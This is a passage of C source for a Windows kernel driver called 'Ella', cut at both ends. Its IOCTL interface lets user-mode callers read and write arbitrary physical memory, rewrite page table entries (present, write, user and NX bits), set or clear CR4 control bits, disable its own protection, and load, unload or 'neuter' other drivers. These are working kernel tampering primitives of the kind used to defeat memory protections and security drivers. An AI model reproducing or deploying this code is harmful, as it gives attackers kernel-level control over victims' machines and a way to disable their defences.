    __except (EXCEPTION_EXECUTE_HANDLER) {
        callStatus = GetExceptionCode();
    }

    if (attached) KeUnstackDetachProcess(&apc);

    SIZE_T freeSize = 0;
    NTSTATUS fst = ZwFreeVirtualMemory(ZwCurrentProcess(), &execBuf, &freeSize, MEM_RELEASE);
    if (!NT_SUCCESS(fst)) DbgPrint("Ella: KernelExec free failed %08X\n", fst);

    return callStatus;
}

static NTSTATUS SafeReadVirtualU64(ULONG_PTR va, UINT64* out) {
    if (!out || !va) return STATUS_INVALID_PARAMETER;
    MM_COPY_ADDRESS src = { 0 };
    src.VirtualAddress = (PVOID)va;
    SIZE_T transferred = 0;
    SIZE_T copied = MmCopyMemory(out, src, sizeof(UINT64), MM_COPY_MEMORY_VIRTUAL, &transferred);
    return (copied == sizeof(UINT64)) ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
}

static NTSTATUS WritePhysicalU64(PHYSICAL_ADDRESS pa, UINT64 val) {
    if (pa.QuadPart == 0) return STATUS_INVALID_PARAMETER;

    /* 1. Check alignment (8-byte alignment for a UINT64) */
    if ((pa.QuadPart & 7) != 0) {
        DbgPrint("[Ella] WritePhysicalU64: unaligned address 0x%llX\n", pa.QuadPart);
        return STATUS_DATATYPE_MISALIGNMENT;
    }

    PVOID virt = NULL;
    NTSTATUS status = STATUS_SUCCESS;

    /* 2. Wrap in SEH to catch hardware faults */
    __try {
        virt = MmMapIoSpace(pa, sizeof(UINT64), MmNonCached);
        if (!virt) {
            DbgPrint("[Ella] WritePhysicalU64: MmMapIoSpace failed for 0x%llX\n", pa.QuadPart);
            status = STATUS_INSUFFICIENT_RESOURCES;
        }
        else {
            *(volatile UINT64*)virt = val;
            /* 3. Verify the write (optional but recommended) */
            if (*(volatile UINT64*)virt != val) {
                status = STATUS_UNSUCCESSFUL;
            }
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        DbgPrint("[Ella] WritePhysicalU64: Exception caught for 0x%llX\n", pa.QuadPart);
        status = GetExceptionCode();
    }

    if (virt) {
        MmUnmapIoSpace(virt, sizeof(UINT64));
    }

    return status;
}

static BOOLEAN IsLa57Enabled(VOID) {
    return (__readcr4() & (1ULL << 12)) != 0;
}

/* Resolve the EPROCESS's DirectoryTableBase at runtime instead of hardcoding */
static ULONG_PTR GetProcessCr3(PEPROCESS process) {
    /* DirectoryTableBase is at a build-dependent offset. On x64 it has been
       +0x28 on most Win10/11 builds, but verify with:
         dt nt!_KPROCESS DirectoryTableBase
       If your build differs, change this constant. */
    return *(ULONG_PTR*)((PUCHAR)process + 0x28);
}




// ADD THIS BLOCK:
static NTSTATUS SafeWriteVirtualU64(ULONG_PTR va, UINT64 val) {
    if (!va) return STATUS_INVALID_PARAMETER;

    __try {
        ProbeForWrite((PVOID)va, sizeof(UINT64), sizeof(UINT64));
        *(volatile UINT64*)va = val;
        return STATUS_SUCCESS;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        DbgPrint("[Ella] SafeWriteVirtualU64: fault at VA=0x%llX\n", (UINT64)va);
        return GetExceptionCode();
    }
}

static NTSTATUS SafeReadPhysicalU64(PHYSICAL_ADDRESS pa, UINT64* out) {
    if (!out || pa.QuadPart == 0) return STATUS_INVALID_PARAMETER;

    MM_COPY_ADDRESS src = { 0 };
    src.PhysicalAddress = pa;
    SIZE_T transferred = 0;

    __try {
        SIZE_T copied = MmCopyMemory(out, src, sizeof(UINT64), MM_COPY_MEMORY_PHYSICAL, &transferred);
        if (copied != sizeof(UINT64)) return STATUS_UNSUCCESSFUL;
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        DbgPrint("[Ella] SafeReadPhysicalU64 fault at PA=0x%llX\n", pa.QuadPart);
        return GetExceptionCode();
    }
    return STATUS_SUCCESS;
}

static NTSTATUS SafeWritePhysicalU64(PHYSICAL_ADDRESS pa, UINT64 val) {
    if (pa.QuadPart == 0) return STATUS_INVALID_PARAMETER;

    PVOID virt = NULL;
    NTSTATUS status = STATUS_SUCCESS;

    __try {
        virt = MmMapIoSpace(pa, sizeof(UINT64), MmNonCached);
        if (!virt) {
            status = STATUS_INSUFFICIENT_RESOURCES;
        }
        else {
            *(volatile UINT64*)virt = val;
            if (*(volatile UINT64*)virt != val) {
                status = STATUS_UNSUCCESSFUL;
            }
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        status = GetExceptionCode();
    }

    if (virt) MmUnmapIoSpace(virt, sizeof(UINT64));

    return status;
}

static NTSTATUS WalkPTE(HANDLE pid, ULONG_PTR va,
    ULONG_PTR* pte_va, UINT64* pte_val,
    UINT64* phys_addr, BOOLEAN* isLargePage)
{
    if (isLargePage) *isLargePage = FALSE;
    if (!pte_va || !pte_val || !phys_addr) return STATUS_INVALID_PARAMETER;
    *pte_va = 0; *pte_val = 0; *phys_addr = 0;

    BOOLEAN isKernelVa = (va >= 0xFFFF800000000000ULL);
    PEPROCESS process = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(isKernelVa ? (HANDLE)4 : pid, &process);
    if (!NT_SUCCESS(st)) return STATUS_INVALID_PARAMETER;
    if (PsGetProcessExitStatus(process) != STATUS_PENDING) {
        ObDereferenceObject(process); return STATUS_PROCESS_IS_TERMINATING;
    }

    ULONG_PTR cr3 = *(ULONG_PTR*)((PUCHAR)process + 0x28);
    if ((cr3 & 0x000FFFFFFFFFF000ULL) == 0) {
        ObDereferenceObject(process); return STATUS_INVALID_PARAMETER;
    }

    ULONG_PTR base = GetPteBase();

    /* --- Attempt 1: PTE base virtual walk --- */
    if (base) {
        BOOLEAN la57 = (__readcr4() & (1ULL << 12)) != 0;
        ULONG_PTR idx[5]; int levels;
        if (la57) {
            idx[0] = (va >> 48) & 0x1FF; idx[1] = (va >> 39) & 0x1FF;
            idx[2] = (va >> 30) & 0x1FF; idx[3] = (va >> 21) & 0x1FF;
            idx[4] = (va >> 12) & 0x1FF; levels = 5;
        }
        else {
            idx[0] = (va >> 39) & 0x1FF; idx[1] = (va >> 30) & 0x1FF;
            idx[2] = (va >> 21) & 0x1FF; idx[3] = (va >> 12) & 0x1FF;
            levels = 4;
        }

        KAPC_STATE apc;
        KeStackAttachProcess(process, &apc);

        /* Must switch CR3 explicitly so the PTE base resolves to the target's tables */
        ULONG_PTR saved_cr3 = __readcr3();
        __writecr3(cr3 & 0x000FFFFFFFFFF000ULL);

        ULONG_PTR entry_va = base + (idx[0] * 8);
        UINT64 entry = 0;
        BOOLEAN ok = FALSE;

        for (int i = 0; i < levels - 1; i++) {
            st = SafeReadVirtualU64(entry_va, &entry);
            if (!NT_SUCCESS(st) || !(entry & 1)) break;

            if (entry & 0x80) { /* large page */
                if (isLargePage) *isLargePage = TRUE;
                if (la57) {
                    if (i == 2)      *phys_addr = (entry & 0x000FFFFFC0000000ULL) + (va & 0x3FFFFFFFULL);
                    else if (i == 3) *phys_addr = (entry & 0x000FFFFFFFE00000ULL) + (va & 0x1FFFFFULL);
                }
                else {
                    if (i == 1)      *phys_addr = (entry & 0x000FFFFFC0000000ULL) + (va & 0x3FFFFFFFULL);
                    else if (i == 2) *phys_addr = (entry & 0x000FFFFFFFE00000ULL) + (va & 0x1FFFFFULL);
                }
                *pte_va = entry_va; *pte_val = entry;
                ok = TRUE; break;
            }
            ULONG_PTR next = (ULONG_PTR)(entry & 0x000FFFFFFFFFF000ULL) >> 12;
            entry_va = base + (next * 8) + (idx[i + 1] * 8);
        }

        if (!ok) {
            st = SafeReadVirtualU64(entry_va, &entry);
            if (NT_SUCCESS(st) && (entry & 1)) {
                *pte_va = entry_va;
                *pte_val = entry;    /* <-- THE PTE VALUE, NOT THE ADDRESS */
                *phys_addr = (entry & 0x000FFFFFFFFFF000ULL) + (va & 0xFFF);
                ok = TRUE;
            }
        }

        __writecr3(saved_cr3);
        KeUnstackDetachProcess(&apc);

        if (ok) {
            DbgPrint("[Ella] WalkPTE(V): va=0x%llX PTE=0x%llX val=0x%llX\n", (UINT64)va, (UINT64)*pte_va, *pte_val);
            ObDereferenceObject(process);
            return STATUS_SUCCESS;
        }
    }

    /* --- Attempt 2: physical walk --- */
    {
        ULONG_PTR idx[4] = {
            (va >> 39) & 0x1FF, (va >> 30) & 0x1FF,
            (va >> 21) & 0x1FF, (va >> 12) & 0x1FF
        };
        PHYSICAL_ADDRESS pa = { .QuadPart = cr3 & 0x000FFFFFFFFFF000ULL };
        UINT64 entry = 0;

        for (int i = 0; i < 3; i++) {
            PHYSICAL_ADDRESS cur = { .QuadPart = pa.QuadPart + (idx[i] * 8) };
            st = SafeReadPhysicalU64(cur, &entry);
            if (!NT_SUCCESS(st) || !(entry & 1)) { ObDereferenceObject(process); return STATUS_NOT_FOUND; }

            if (entry & 0x80) {
                if (isLargePage) *isLargePage = TRUE;
                if (i == 1) *phys_addr = (entry & 0x000FFFFFC0000000ULL) + (va & 0x3FFFFFFFULL);
                else        *phys_addr = (entry & 0x000FFFFFFFE00000ULL) + (va & 0x1FFFFFULL);
                *pte_va = cur.QuadPart; *pte_val = entry;
                ObDereferenceObject(process); return STATUS_SUCCESS;
            }
            pa.QuadPart = entry & 0x000FFFFFFFFFF000ULL;
        }

        PHYSICAL_ADDRESS pte = { .QuadPart = pa.QuadPart + (idx[3] * 8) };
        st = SafeReadPhysicalU64(pte, &entry);
        if (!NT_SUCCESS(st) || !(entry & 1)) { ObDereferenceObject(process); return STATUS_NOT_FOUND; }

        *pte_va = pte.QuadPart;
        *pte_val = entry; /* <-- THE PTE VALUE */
        *phys_addr = (entry & 0x000FFFFFFFFFF000ULL) + (va & 0xFFF);
        ObDereferenceObject(process);
        return STATUS_SUCCESS;
    }
}

/* ================================================================== */
/* Dispatch                                                            */
/* ================================================================== */




static NTSTATUS DispatchCreate(PDEVICE_OBJECT D, PIRP Irp) {
    UNREFERENCED_PARAMETER(D);
    if (!CallerAllowed()) {
        Irp->IoStatus.Status = STATUS_ACCESS_DENIED;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_ACCESS_DENIED;
    }
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}   /* <-- this was missing */

static NTSTATUS DispatchClose(PDEVICE_OBJECT D, PIRP Irp) {
    UNREFERENCED_PARAMETER(D);
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}
static NTSTATUS DispatchIoctl(PDEVICE_OBJECT D, PIRP Irp) {
    UNREFERENCED_PARAMETER(D);
    PIO_STACK_LOCATION stk = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS status = STATUS_INVALID_DEVICE_REQUEST;
    ULONG info = 0;
    ULONG code = stk->Parameters.DeviceIoControl.IoControlCode;
    ULONG inLen = stk->Parameters.DeviceIoControl.InputBufferLength;
    ULONG outLen = stk->Parameters.DeviceIoControl.OutputBufferLength;

    ELLA_LOG("[Ella] IOCTL code=0x%08X in=%lu out=%lu\n", code, inLen, outLen);

    if (!CallerAllowed()) {
        ELLA_LOG("[Ella] IOCTL rejected: caller not PopKernEL nor elevated\n");
        status = STATUS_ACCESS_DENIED;
        goto done;
    }

    if (code == IOCTL_CLEAN_ELLA_SERVICE) {
        if (CallerIsPopKernel()) {
            /* Only PopKernEL can reach this branch. */
            BeginInternalRegOp();
            {
                UNICODE_STRING kp;
                RtlInitUnicodeString(&kp, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\Ella");
                OBJECT_ATTRIBUTES oa = { sizeof(oa) };
                InitializeObjectAttributes(&oa, &kp, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
                status = ZwDeleteKey(&oa);
            }
            EndInternalRegOp();

            if (NT_SUCCESS(status))
                ELLA_LOG("[Ella] IOCTL_CLEAN_ELLA_SERVICE: key deleted\n");
            else
                ELLA_LOG("[Ella] IOCTL_CLEAN_ELLA_SERVICE: ZwDeleteKey failed 0x%08X\n", status);
        }
        else {
            ELLA_LOG("[Ella] IOCTL_CLEAN_ELLA_SERVICE: denied (pid %p)\n", PsGetCurrentProcessId());
            status = STATUS_ACCESS_DENIED;
        }
        goto done;
    }

    if (code == IOCTL_SET_LOG_ENABLED) {
        if (inLen >= sizeof(ULONG)) {
            ULONG enable = *(ULONG*)Irp->AssociatedIrp.SystemBuffer;
            if (enable) {
                InterlockedExchange(&g_LogEnabled, 1);
                ELLA_LOG("[Ella] File logging enabled\n");
            }
            else {
                ELLA_LOG("[Ella] File logging disabled\n");
                InterlockedExchange(&g_LogEnabled, 0);
                KeWaitForSingleObject(&g_LogMutex, Executive, KernelMode, FALSE, NULL);
                if (g_LogFileHandle) { ZwClose(g_LogFileHandle); g_LogFileHandle = NULL; g_LogFileOffset.QuadPart = 0; }
                KeReleaseMutex(&g_LogMutex, FALSE);
            }
            status = STATUS_SUCCESS;
        }
        else status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }
    if (code == IOCTL_CLEAR_LOG) {
        KeWaitForSingleObject(&g_LogMutex, Executive, KernelMode, FALSE, NULL);
        if (g_LogFileHandle) {
            FILE_END_OF_FILE_INFORMATION eof = { 0 };
            IO_STATUS_BLOCK iosb = { 0 };
            eof.EndOfFile.QuadPart = 0;
            ZwSetInformationFile(g_LogFileHandle, &iosb, &eof, sizeof(eof), FileEndOfFileInformation);
            g_LogFileOffset.QuadPart = 0;
        }
        KeReleaseMutex(&g_LogMutex, FALSE);
        status = STATUS_SUCCESS;
        goto done;
    }
    if (code == IOCTL_DELETE_LOG) {
        KeWaitForSingleObject(&g_LogMutex, Executive, KernelMode, FALSE, NULL);
        if (g_LogFileHandle) { ZwClose(g_LogFileHandle); g_LogFileHandle = NULL; g_LogFileOffset.QuadPart = 0; }
        UNICODE_STRING p; RtlInitUnicodeString(&p, L"\\SystemRoot\\Temp\\Ella.log");
        OBJECT_ATTRIBUTES oa = { sizeof(oa) };
        InitializeObjectAttributes(&oa, &p, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
        FILE_DISPOSITION_INFORMATION di = { TRUE };
        IO_STATUS_BLOCK iosb = { 0 };
        HANDLE h = NULL;
        NTSTATUS ds = ZwCreateFile(&h, DELETE | SYNCHRONIZE, &oa, &iosb,
            NULL, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
            FILE_OPEN, FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
        if (NT_SUCCESS(ds)) {
            ZwSetInformationFile(h, &iosb, &di, sizeof(di), FileDispositionInformation);
            ZwClose(h);
        }
        KeReleaseMutex(&g_LogMutex, FALSE);
        status = NT_SUCCESS(ds) ? STATUS_SUCCESS : ds;
        goto done;
    }
    if (code == IOCTL_LOG_STATUS) {
        if (outLen >= sizeof(ULONG)) {
            ULONG s = 0;
            if (InterlockedCompareExchange(&g_LogEnabled, 0, 0) != 0) s |= 0x01;
            KeWaitForSingleObject(&g_LogMutex, Executive, KernelMode, FALSE, NULL);
            if (g_LogFileHandle) s |= 0x02;
            *(ULONG*)Irp->AssociatedIrp.SystemBuffer = s;
            KeReleaseMutex(&g_LogMutex, FALSE);
            info = sizeof(ULONG);
            status = STATUS_SUCCESS;
        }
        else status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }
    if (code == IOCTL_DISABLE_PROTECTION) {
        if (ExGetPreviousMode() != KernelMode && !CallerIsPopKernel()) {
            status = STATUS_ACCESS_DENIED;
            goto done;
        }
        g_ProtectionDisabled = TRUE;
        SetProtectedTarget(NULL);
        status = STATUS_SUCCESS;
        goto done;
    }

    if (code == IOCTL_SOFT_DISABLE) {
        if (ExGetPreviousMode() != KernelMode && !CallerIsPopKernel()) {
            status = STATUS_ACCESS_DENIED; goto done;
        }
        g_ProtectionDisabled = TRUE;
        SetProtectedTarget(NULL);
        KeSetEvent(&g_ReElevateStop, IO_NO_INCREMENT, FALSE);
        ELLA_LOG("[Ella] Soft-disabled\n");
        status = STATUS_SUCCESS;
        goto done;
    }
    if (code == IOCTL_SOFT_ENABLE) {
        if (ExGetPreviousMode() != KernelMode && !CallerIsPopKernel()) {
            status = STATUS_ACCESS_DENIED; goto done;
        }
        g_ProtectionDisabled = FALSE;
        KIRQL i;
        KeAcquireSpinLock(&g_DeniedLock, &i); g_DeniedCount = 0; KeReleaseSpinLock(&g_DeniedLock, i);
        KIRQL j;
        KeAcquireSpinLock(&g_ProtectedIdsLock, &j);
        RtlZeroMemory(g_ProtectedIds, sizeof(g_ProtectedIds));
        g_ProtectedIdCount = 0;
        KeReleaseSpinLock(&g_ProtectedIdsLock, j);
        KeClearEvent(&g_ReElevateStop);
        CaptureProtectedFileIds();
        ELLA_LOG("[Ella] Re-enabled\n");
        status = STATUS_SUCCESS;
        goto done;
    }
    if (code == IOCTL_DRIVER_STATUS) {
        if (outLen >= sizeof(ULONG)) {
            ULONG s = 0;
            if (g_ProtectionDisabled) s |= 0x01;
            if (g_ObProcessHandle)     s |= 0x02;
            if (g_Filter)              s |= 0x04;
            if (g_RegCallbackRegistered) s |= 0x08;
            if (InterlockedCompareExchange(&g_LogEnabled, 0, 0)) s |= 0x10;
            *(ULONG*)Irp->AssociatedIrp.SystemBuffer = s;
            info = sizeof(ULONG); status = STATUS_SUCCESS;
        }
        else status = STATUS_BUFFER_TOO_SMALL;
        goto done;
    }


    if (code == IOCTL_DRV_LIST) {
        ULONG maxEntries = (outLen > sizeof(ULONG) * 2)
            ? (outLen - sizeof(ULONG) * 2) / sizeof(DRV_ENTRY) : 0;
        if (maxEntries == 0) { status = STATUS_BUFFER_TOO_SMALL; goto done; }
        PDRV_LIST_HDR hdr = (PDRV_LIST_HDR)Irp->AssociatedIrp.SystemBuffer;
        ULONG count = 0;
        NTSTATUS ls = EnumDriverServices(hdr->Entries, maxEntries, &count);
        if (NT_SUCCESS(ls)) {
            for (ULONG i = 0; i < count; i++) {
                PCWSTR base = BaseNameOf(hdr->Entries[i].ImagePath);
                hdr->Entries[i].Loaded = IsImageLoadedByBase(base) ? TRUE : FALSE;
                hdr->Entries[i].State = hdr->Entries[i].Loaded ? 4 : 1;
                hdr->Entries[i].Neutered = NeuterIsMarked(hdr->Entries[i].ServiceName);
            }
            hdr->Count = count;
            info = sizeof(ULONG) * 2 + count * sizeof(DRV_ENTRY);
            status = STATUS_SUCCESS;
        }
        else status = ls;
        goto done;
    }
    if (code == IOCTL_DRV_LOAD) {
        if (inLen < sizeof(DRV_REQ)) { status = STATUS_BUFFER_TOO_SMALL; goto done; }
        PDRV_REQ r = (PDRV_REQ)Irp->AssociatedIrp.SystemBuffer;
        if (!r->Name[0] || !r->Path[0]) { status = STATUS_INVALID_PARAMETER; goto done; }
        status = DrvLoadByName(r->Name, r->Path, (r->Flags & 1) ? TRUE : FALSE);
        ELLA_LOG("[Ella] IOCTL_DRV_LOAD '%ws' -> 0x%08X\n", r->Name, status);
        goto done;
    }
    if (code == IOCTL_DRV_UNLOAD) {
        if (inLen < sizeof(DRV_REQ)) { status = STATUS_BUFFER_TOO_SMALL; goto done; }
        PDRV_REQ r = (PDRV_REQ)Irp->AssociatedIrp.SystemBuffer;
        if (!r->Name[0]) { status = STATUS_INVALID_PARAMETER; goto done; }
        status = DrvUnloadByName(r->Name);
        ELLA_LOG("[Ella] IOCTL_DRV_UNLOAD '%ws' -> 0x%08X\n", r->Name, status);
        goto done;
    }
    if (code == IOCTL_DRV_NEUTER) {
        if (inLen < sizeof(DRV_REQ)) { status = STATUS_BUFFER_TOO_SMALL; goto done; }
        PDRV_REQ r = (PDRV_REQ)Irp->AssociatedIrp.SystemBuffer;
        if (!r->Name[0]) { status = STATUS_INVALID_PARAMETER; goto done; }
        status = NeuterDriverDispatch(r->Name, NULL);
        ELLA_LOG("[Ella] IOCTL_DRV_NEUTER '%ws' -> 0x%08X\n", r->Name, status);
        goto done;
    }




    // ======================================================================
// PTE EDITOR IOCTLS


    if (code == IOCTL_PTE_READ) {
        if (inLen < sizeof(PTE_REQ) || outLen < sizeof(PTE_RES)) {
            status = STATUS_BUFFER_TOO_SMALL; goto done;
        }
        PTE_REQ* req = (PTE_REQ*)Irp->AssociatedIrp.SystemBuffer;
        PTE_RES* res = (PTE_RES*)Irp->AssociatedIrp.SystemBuffer;

        if (req->ProcessName[0] != L'\0') {
            BOOLEAN found = FALSE;
            req->Pid = (HANDLE)FindPidByImageName(req->ProcessName, &found);
            if (!found) {
                res->Status = STATUS_NOT_FOUND; info = sizeof(PTE_RES);
                status = STATUS_NOT_FOUND; goto done;
            }
        }

        ULONG_PTR pte_va = 0;
        UINT64 pte_val = 0, phys_addr = 0;
        BOOLEAN largePage = FALSE;
        status = WalkPTE(req->Pid, req->VirtualAddress,
            &pte_va, &pte_val, &phys_addr, &largePage);

        res->VirtualAddress = req->VirtualAddress;
        res->Status = status;
        res->Success = NT_SUCCESS(status);
        res->IsLargePage = largePage;
        if (NT_SUCCESS(status)) {
            res->PhysicalAddress = phys_addr;
            res->PteAddress = pte_va;
            res->PteValue = pte_val;
        }
        info = sizeof(PTE_RES);
        goto done;
    }

    if (code == IOCTL_PTE_WRITE) {
        if (inLen < sizeof(PTE_REQ)) { status = STATUS_BUFFER_TOO_SMALL; goto done; }
        PTE_REQ* req = (PTE_REQ*)Irp->AssociatedIrp.SystemBuffer;

        if (req->ProcessName[0] != L'\0') {
            BOOLEAN found = FALSE;
            req->Pid = (HANDLE)FindPidByImageName(req->ProcessName, &found);
            if (!found) { status = STATUS_NOT_FOUND; goto done; }
        }

        ULONG_PTR pte_va = 0;
        UINT64 old_pte = 0, phys_addr = 0;
        BOOLEAN largePage = FALSE;
        status = WalkPTE(req->Pid, req->VirtualAddress,
            &pte_va, &old_pte, &phys_addr, &largePage);
        if (!NT_SUCCESS(status)) goto done;
        if (largePage) { status = STATUS_NOT_SUPPORTED; goto done; }

        /* Compute new_pte from flags */
        UINT64 new_pte = old_pte;
        BOOLEAN clear = (req->Flags & PTE_EDIT_CLEAR) != 0;
        UINT32 edited = 0;
        if (req->Flags & PTE_EDIT_PRESENT) { if (clear) new_pte &= ~1ULL; else new_pte |= 1ULL; edited |= PTE_EDIT_PRESENT; }
        if (req->Flags & PTE_EDIT_WRITE) { if (clear) new_pte &= ~2ULL; else new_pte |= 2ULL; edited |= PTE_EDIT_WRITE; }
        if (req->Flags & PTE_EDIT_USER) { if (clear) new_pte &= ~4ULL; else new_pte |= 4ULL; edited |= PTE_EDIT_USER; }
        if (req->Flags & PTE_EDIT_NX) { if (clear) new_pte &= ~(1ULL << 63); else new_pte |= (1ULL << 63); edited |= PTE_EDIT_NX; }
        if (edited == 0) new_pte = req->NewPteValue;

        if ((new_pte & 1) && ((new_pte >> 12) & 0xFFFFFFFFFFULL) == 0) {
            status = STATUS_INVALID_PARAMETER; goto done;
        }

        BOOLEAN isVirtualPte = (pte_va >= 0xFFFF800000000000ULL);
        DbgPrint("[Ella] PTE_WRITE: %s path, target=0x%llX old=0x%llX new=0x%llX\n",
            isVirtualPte ? "virtual" : "physical",
            (UINT64)pte_va, old_pte, new_pte);

        if (isVirtualPte) {
            /* Virtual path: attach, switch CR3, write through PTE base */
            PEPROCESS process = NULL;
            if (!NT_SUCCESS(PsLookupProcessByProcessId(req->Pid, &process))) {
                status = STATUS_INVALID_PARAMETER; goto done;
            }
            ULONG_PTR cr3 = *(ULONG_PTR*)((PUCHAR)process + 0x28);

            KAPC_STATE apc;
            KeStackAttachProcess(process, &apc);
            ULONG_PTR saved = __readcr3();
            __writecr3(cr3 & 0x000FFFFFFFFFF000ULL);

            NTSTATUS wst = SafeWriteVirtualU64(pte_va, new_pte);
            if (NT_SUCCESS(wst)) {
                __invlpg((PVOID)req->VirtualAddress);
                UINT64 verify = 0;
                SafeReadVirtualU64(pte_va, &verify);
                status = (verify == new_pte) ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
            }
            else {
                status = wst;
            }

            __writecr3(saved);
            KeUnstackDetachProcess(&apc);
            ObDereferenceObject(process);
        }
        else {
            /* Physical path: MmMapIoSpaceEx write — no CR3 switch, no PTE base needed */
            PHYSICAL_ADDRESS pa = { .QuadPart = pte_va };
            status = SafeWritePhysicalU64(pa, new_pte);
            if (NT_SUCCESS(status)) {
                UINT64 verify = 0;
                SafeReadPhysicalU64(pa, &verify);
                if (verify != new_pte) status = STATUS_UNSUCCESSFUL;
            }
        }

        if (NT_SUCCESS(status)) {
#pragma warning(push)
#pragma warning(disable: 4152)
            KeIpiGenericCall((PKIPI_BROADCAST_WORKER)FlushTlbOnAllCpus,
                (ULONG_PTR)req->VirtualAddress);
#pragma warning(pop)
        }

        *(NTSTATUS*)Irp->AssociatedIrp.SystemBuffer = status;
        info = sizeof(NTSTATUS);
        goto done;
    }

    if (code == IOCTL_CR4_TOGGLE) {
        if (inLen < sizeof(CR4_REQ)) { status = STATUS_BUFFER_TOO_SMALL; goto done; }
        CR4_REQ* req = (CR4_REQ*)Irp->AssociatedIrp.SystemBuffer;

        UINT64 old = __readcr4();
        UINT64 want = (old | req->BitsToSet) & ~req->BitsToClear;

        DbgPrint("[Ella] CR4: old=0x%llX set=0x%llX clr=0x%llX new=0x%llX\n",
            old, req->BitsToSet, req->BitsToClear, want);

        __writecr4(want);
        UINT64 verify = __readcr4();

        if (verify != want) {
            DbgPrint("[Ella] CR4 write BLOCKED (readback=0x%llX, HVCI?)\n", verify);
            status = STATUS_ACCESS_DENIED;
        }
        else {
            status = STATUS_SUCCESS;
        }

        *(NTSTATUS*)Irp->AssociatedIrp.SystemBuffer = status;
        info = sizeof(NTSTATUS);
        goto done;
    }

    if (code == IOCTL_PHYS_READ) {
        if (inLen < sizeof(PHYS_REQ)) { status = STATUS_BUFFER_TOO_SMALL; goto done; }
        PHYS_REQ* req = (PHYS_REQ*)Irp->AssociatedIrp.SystemBuffer;

        if (req->Size == 0 || req->Size > PHYS_MAX_XFER) {
            status = STATUS_INVALID_PARAMETER; goto done;
        }
        if (outLen < sizeof(PHYS_RES) + req->Size) {
            status = STATUS_BUFFER_TOO_SMALL; goto done;
        }

        PHYS_RES* res = (PHYS_RES*)Irp->AssociatedIrp.SystemBuffer;
        PUCHAR out = (PUCHAR)Irp->AssociatedIrp.SystemBuffer + sizeof(PHYS_RES);

        MM_COPY_ADDRESS src = { 0 };
        src.PhysicalAddress.QuadPart = req->PhysicalAddress;
        SIZE_T transferred = 0;
        SIZE_T copied = MmCopyMemory(out, src, req->Size,
            MM_COPY_MEMORY_PHYSICAL, &transferred);

        res->Status = (copied == req->Size) ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
        res->BytesTransferred = (UINT32)copied;
        info = sizeof(PHYS_RES) + (ULONG)copied;
        status = res->Status;
        goto done;
    }

    if (code == IOCTL_PHYS_WRITE) {
        if (inLen < sizeof(PHYS_REQ)) { status = STATUS_BUFFER_TOO_SMALL; goto done; }
        PHYS_REQ* req = (PHYS_REQ*)Irp->AssociatedIrp.SystemBuffer;

        if (req->Size == 0 || req->Size > PHYS_MAX_XFER) {
            status = STATUS_INVALID_PARAMETER; goto done;
        }
        if (inLen < sizeof(PHYS_REQ) + req->Size) {
            status = STATUS_BUFFER_TOO_SMALL; goto done;
        }

        PUCHAR in = (PUCHAR)Irp->AssociatedIrp.SystemBuffer + sizeof(PHYS_REQ);

        PHYSICAL_ADDRESS pa = { .QuadPart = req->PhysicalAddress };
        PVOID mapped = MmMapIoSpaceEx(pa, req->Size, PAGE_READWRITE | PAGE_NOCACHE);
        if (!mapped) {
            status = STATUS_INSUFFICIENT_RESOURCES;
        }
        else {
            RtlCopyMemory(mapped, in, req->Size);
            MmUnmapIoSpace(mapped, req->Size);
            status = STATUS_SUCCESS;
        }

        *(NTSTATUS*)Irp->AssociatedIrp.SystemBuffer = status;
        info = sizeof(NTSTATUS);
        goto done;
    }



    if (code == IOCTL_GET_MODULE_BY_ADDR) {
        if (inLen < sizeof(MOD_REQ) || outLen < sizeof(MOD_RES)) {
            status = STATUS_BUFFER_TOO_SMALL;
            info = 0;
            goto done;
        }

        MOD_REQ localReq;
        RtlCopyMemory(&localReq, Irp->AssociatedIrp.SystemBuffer, sizeof(MOD_REQ));

        MOD_RES* res = (MOD_RES*)Irp->AssociatedIrp.SystemBuffer;
        RtlZeroMemory(res, sizeof(MOD_RES));
        res->Status = STATUS_NOT_FOUND;

        if (localReq.ProcessName[0] != L'\0') {
            BOOLEAN found = FALSE;
            localReq.Pid = (HANDLE)FindPidByImageName(localReq.ProcessName, &found);
            if (!found) { info = sizeof(MOD_RES); status = STATUS_SUCCESS; goto done; }
        }

        BOOLEAN isKernel = (localReq.Address >= 0xFFFF800000000000ULL);

        if (isKernel) {
            PERESOURCE pRes = ResolvePsLoadedModuleResource();
            BOOLEAN locked = FALSE;

            __try {
                if (pRes) {
                    KeEnterCriticalRegion();
                    ExAcquireResourceSharedLite(pRes, TRUE);
                    locked = TRUE;
                }

                PLDR_DATA_TABLE_ENTRY_X entry =
                    (PLDR_DATA_TABLE_ENTRY_X)PsLoadedModuleList->Flink;

                while (entry != (PLDR_DATA_TABLE_ENTRY_X)PsLoadedModuleList) {
                    ULONG_PTR base = (ULONG_PTR)entry->DllBase;
                    ULONG_PTR size = (ULONG_PTR)entry->SizeOfImage;
                    if (localReq.Address >= base && localReq.Address < base + size) {
                        res->Found = TRUE;
                        res->ModuleBase = base;
                        res->ModuleSize = size;
                        if (entry->BaseDllName.Buffer && entry->BaseDllName.Length > 0) {
                            ULONG copyLen = entry->BaseDllName.Length;
